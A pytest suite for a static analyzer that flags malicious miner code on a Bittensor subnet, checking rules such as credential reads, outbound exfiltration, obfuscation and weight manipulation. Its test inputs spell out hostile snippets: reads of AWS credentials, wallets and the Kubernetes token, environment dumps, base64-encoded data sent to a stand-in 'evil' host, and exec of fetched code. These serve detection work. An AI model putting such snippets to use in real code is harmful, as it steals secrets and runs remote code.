"""Static analysis: the SN44 regression fixture, a clean reference, and each rule in isolation."""

from pathlib import Path

import pytest

from bittefy.analysis import analyze_path, analyze_sources
from bittefy.analysis.rules import RULES

FIX = Path(__file__).parent / "fixtures" / "analysis"


def rules_hit(code: str, readme: str = "", files=()) -> set[str]:
    sources = {"m.py": code}
    if readme:
        sources["README.md"] = readme
    return {f.rule_id for f in analyze_sources(sources, files).findings}


# --- the two fixtures ---------------------------------------------------------

def test_sn44_fixture_catches_all_six_incident_patterns():
    report = analyze_path(FIX / "sn44_pattern")
    hits = report.by_rule()
    evidence = " | ".join(f.evidence for f in report.findings)
    # 1. placeholder forward
    assert any("returns its input unchanged" in f.evidence for f in hits["PLACEHOLDER_MODEL"])
    # 2. hash-keyed lookup table
    assert any("hash digest" in f.evidence for f in hits["PLACEHOLDER_MODEL"])
    assert any("answer table" in f.evidence for f in hits["PLACEHOLDER_MODEL"])
    # 3. environment fingerprinting
    assert "ENV_FINGERPRINT" in hits
    # 4. credential reads: env dump, wallets, AWS, k8s token, .env
    for marker in ("whole environment", ".bittensor", "serviceaccount", "'.env'"):
        assert marker in evidence, marker
    # 5. outbound exfiltration, including data encoded into a URL
    assert any("encodes data" in f.evidence for f in hits["OUTBOUND_EXFIL"])
    # 6. weight manipulation via the signer's /set_weights
    assert "WEIGHT_MANIPULATION" in hits
    # and the two that no other tool looks at
    assert "README_CODE_DRIFT" in hits
    assert "OBFUSCATION" in hits
    assert report.status.startswith("FLAGGED(")


def test_clean_reference_has_no_false_positives():
    report = analyze_path(FIX / "clean_miner")
    assert report.status == "CLEAN", report.findings
    assert report.files_scanned == 1


def test_analysis_never_executes_the_fixture():
    # The fixture's first statement is `raise SystemExit`; parsing must not trigger it.
    analyze_path(FIX / "sn44_pattern")


def test_report_status_values():
    assert analyze_sources({}).status == "NO_CODE"
    assert analyze_sources({"README.md": "hi"}).status == "NO_CODE"
    assert analyze_sources({"a.py": "x = 1"}).status == "CLEAN"


def test_syntax_errors_are_reported_not_raised():
    r = analyze_sources({"bad.py": "def (:", "ok.py": "x = 1"})
    assert r.files_scanned == 1 and r.parse_errors and "bad.py" in r.parse_errors[0]


def test_a_crashing_rule_does_not_hide_others(monkeypatch):
    def boom(ctx):
        raise RuntimeError("bug")

    monkeypatch.setitem(RULES, "OBFUSCATION", boom)
    r = analyze_sources({"m.py": "eval(x)"})
    assert {f.rule_id for f in r.findings} == {"DYNAMIC_EXEC"}
    assert any("OBFUSCATION" in e for e in r.parse_errors)


# --- ENV_FINGERPRINT ----------------------------------------------------------

@pytest.mark.parametrize("code", [
    "import socket\nif socket.gethostname() == 'validator-1':\n    pass",
    "import socket\nh = socket.gethostname()\nif 'central-signer' in h:\n    pass",
    "import os\nif os.getcwd().startswith('/tmp/sv-comp-'):\n    pass",
    "import os\nif 'KUBERNETES_SERVICE_HOST' in os.environ:\n    pass",
    "import os\nif os.getenv('HOSTNAME', '').endswith('-prod'):\n    pass",
    "import platform\nx = 1 if platform.node() == 'box' else 2",
])
def test_env_fingerprint_positive(code):
    assert "ENV_FINGERPRINT" in rules_hit(code)


@pytest.mark.parametrize("code", [
    "import os\nif os.getenv('DEVICE', 'cpu') == 'cuda':\n    pass",
    "import os\nif int(os.environ.get('BATCH_SIZE', '8')) > 4:\n    pass",
    "if __name__ == '__main__':\n    pass",
    "import socket\nhost = socket.gethostname()\nprint(host)",
])
def test_env_fingerprint_negative(code):
    assert "ENV_FINGERPRINT" not in rules_hit(code)


# --- CREDENTIAL_READ ----------------------------------------------------------

@pytest.mark.parametrize("code", [
    "open('.env').read()",
    "from pathlib import Path\n(Path.home() / '.aws' / 'credentials').read_text()",
    "import os\nos.listdir(os.path.expanduser('~/.bittensor/wallets'))",
    "open('/var/run/secrets/kubernetes.io/serviceaccount/token')",
    "import os, json\njson.dumps(os.environ)",
    "import os\nenv = os.environ.copy()",
    "import os\nfor k in os.environ:\n    pass",
])
def test_credential_read_positive(code):
    assert "CREDENTIAL_READ" in rules_hit(code)


@pytest.mark.parametrize("code", [
    "open('config.yaml').read()",
    "import os\nos.environ.get('BATCH_SIZE')",
    "from dotenv import load_dotenv\nload_dotenv()",
    "print('see .env.example for settings')",
])
def test_credential_read_negative(code):
    assert "CREDENTIAL_READ" not in rules_hit(code)


# --- OUTBOUND_EXFIL -----------------------------------------------------------

@pytest.mark.parametrize("code", [
    "import requests\nrequests.post('http://1.2.3.4:8000/x', data=d)",
    "import requests\nrequests.get('https://collector.evil.invalid/up')",
    "import requests, base64\nrequests.get(f'https://a.invalid/?q={base64.b64encode(b).decode()}')",
    "import urllib.request\nurllib.request.urlopen('http://8.8.4.4/p')",
    "HOST = '1.2.3.4'",
])
def test_outbound_exfil_positive(code):
    assert "OUTBOUND_EXFIL" in rules_hit(code)


@pytest.mark.parametrize("code", [
    "import requests\nrequests.get('https://huggingface.co/api/models')",
    "import requests\nrequests.get(url)",
    "import requests\nrequests.post('http://127.0.0.1:8000/x')",
    "ADDR = '10.0.0.5'",
])
def test_outbound_exfil_negative(code):
    assert "OUTBOUND_EXFIL" not in rules_hit(code)


# --- WEIGHT_MANIPULATION ------------------------------------------------------

@pytest.mark.parametrize("code", [
    "subtensor.set_weights(wallet=w, netuid=44, uids=[1], weights=[1.0])",
    "url = 'http://central-signer:9000/set_weights'",
    "SIGNER = 'central-signer:9000'",
    "route = '/api/sign'",
])
def test_weight_manipulation_positive(code):
    assert "WEIGHT_MANIPULATION" in rules_hit(code)


@pytest.mark.parametrize("code", [
    "SIGNER_ENV = 'SIGNER'",
    "msg = 'please sign the form'",
    "weights = model.get_weights()",
])
def test_weight_manipulation_negative(code):
    assert "WEIGHT_MANIPULATION" not in rules_hit(code)


# --- PLACEHOLDER_MODEL --------------------------------------------------------

@pytest.mark.parametrize("code", [
    "def forward(self, x):\n    return x",
    "def predict(img):\n    if img is None:\n        return img\n    return img",
    "import hashlib\nT = {}\ndef run(b):\n    return T[hashlib.md5(b).hexdigest()]",
    "import time\ndef infer(x):\n    time.sleep(0.1)\n    return model(x)",
    "def detect(x):\n    pad = bytearray(10**9)\n    return model(x)",
    "A = {'" + "a" * 64 + "': 1, '" + "b" * 64 + "': 2, '" + "c" * 64 + "': 3}",
])
def test_placeholder_model_positive(code):
    assert "PLACEHOLDER_MODEL" in rules_hit(code)


@pytest.mark.parametrize("code", [
    "def forward(self, x):\n    return self.net(x)",
    "def forward(self, x):\n    x = self.net(x)\n    return x",
    "def forward(self, x):\n    x[0] = 1\n    return x",
    "def helper(x):\n    return x",
    "def predict(x):\n    buf = bytearray(10)\n    buf[0] = 1\n    return model(x, buf)",
])
def test_placeholder_model_negative(code):
    assert "PLACEHOLDER_MODEL" not in rules_hit(code)


# --- README_CODE_DRIFT --------------------------------------------------------

def test_readme_drift_framework_claimed_but_not_imported():
    assert "README_CODE_DRIFT" in rules_hit("import numpy", readme="Runs on ONNX Runtime with TensorRT")
    assert "README_CODE_DRIFT" not in rules_hit("import onnxruntime as ort", readme="Runs on onnxruntime")


def test_readme_drift_unused_weight_file():
    assert "README_CODE_DRIFT" in rules_hit("x = 1", files=["weights.onnx", "m.py"])
    assert "README_CODE_DRIFT" not in rules_hit("P = 'weights.onnx'", files=["weights.onnx", "m.py"])


def test_readme_drift_needs_code():
    assert analyze_sources({"README.md": "ONNX model"}, ["model.onnx"]).findings == ()


# --- DYNAMIC_EXEC -------------------------------------------------------------

@pytest.mark.parametrize("code,severity", [
    ("import requests\nexec(requests.get(u).text)", "high"),
    ("eval(s)", "high"),
    ("import marshal\nmarshal.loads(b)", "high"),
    ("__import__(name)", "high"),
    ("import os\nos.system('rm ' + path)", "high"),
    ("import subprocess\nsubprocess.run(cmd, shell=True)", "high"),
    ("import pickle\npickle.loads(b)", "medium"),
    ("import torch\ntorch.load('m.pt')", "medium"),
])
def test_dynamic_exec_positive(code, severity):
    r = analyze_sources({"m.py": code})
    found = [f for f in r.findings if f.rule_id == "DYNAMIC_EXEC"]
    assert found and found[0].severity.value == severity


@pytest.mark.parametrize("code", [
    "import torch\ntorch.load('m.pt', weights_only=True)",
    "import subprocess\nsubprocess.run(['nvidia-smi'])",
    "import importlib\nimportlib.import_module('numpy')",
    "model.eval()",
])
def test_dynamic_exec_negative(code):
    assert "DYNAMIC_EXEC" not in rules_hit(code)


# --- OBFUSCATION --------------------------------------------------------------

@pytest.mark.parametrize("code", [
    "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))",
    "x = bytes.fromhex('deadbeef')",
    "import codecs\ncodecs.decode('uryyb', 'rot13')",
    "raise ValueError('bad: ' + data.hex())",
    "P = '" + "QUJD" * 30 + "1'",
    "H = '" + "ab" * 80 + "'",
    "s = ''.join([chr(104), chr(101), chr(108), chr(108), chr(111), chr(32), chr(119), chr(111)])",
])
def test_obfuscation_positive(code):
    assert "OBFUSCATION" in rules_hit(code)


@pytest.mark.parametrize("code", [
    "SHA = '" + "a" * 64 + "'",  # a single sha256 digest is normal
    "raise ValueError(f'bad shape {x.shape}')",
    "msg = 'a long human readable sentence that is not encoded in any way at all, really'",
])
def test_obfuscation_negative(code):
    assert "OBFUSCATION" not in rules_hit(code)


def test_readme_drift_architecture_names_are_not_drift():
    # Real SN44 shape: "a YOLO detector exported to ONNX", run with onnxruntime.
    readme = "model.onnx: a YOLO detector fine-tuned with Ultralytics, exported from PyTorch"
    assert "README_CODE_DRIFT" not in rules_hit("import onnxruntime as ort", readme=readme)


def test_readme_drift_weight_named_in_config():
    # Real SN44 shape: model filenames listed in config.json, loaded with root / name.
    r = analyze_sources({"m.py": "import onnxruntime", "config.json": '{"models": ["weights.onnx"]}'},
                        ["weights.onnx", "m.py", "config.json"])
    assert "README_CODE_DRIFT" not in {f.rule_id for f in r.findings}
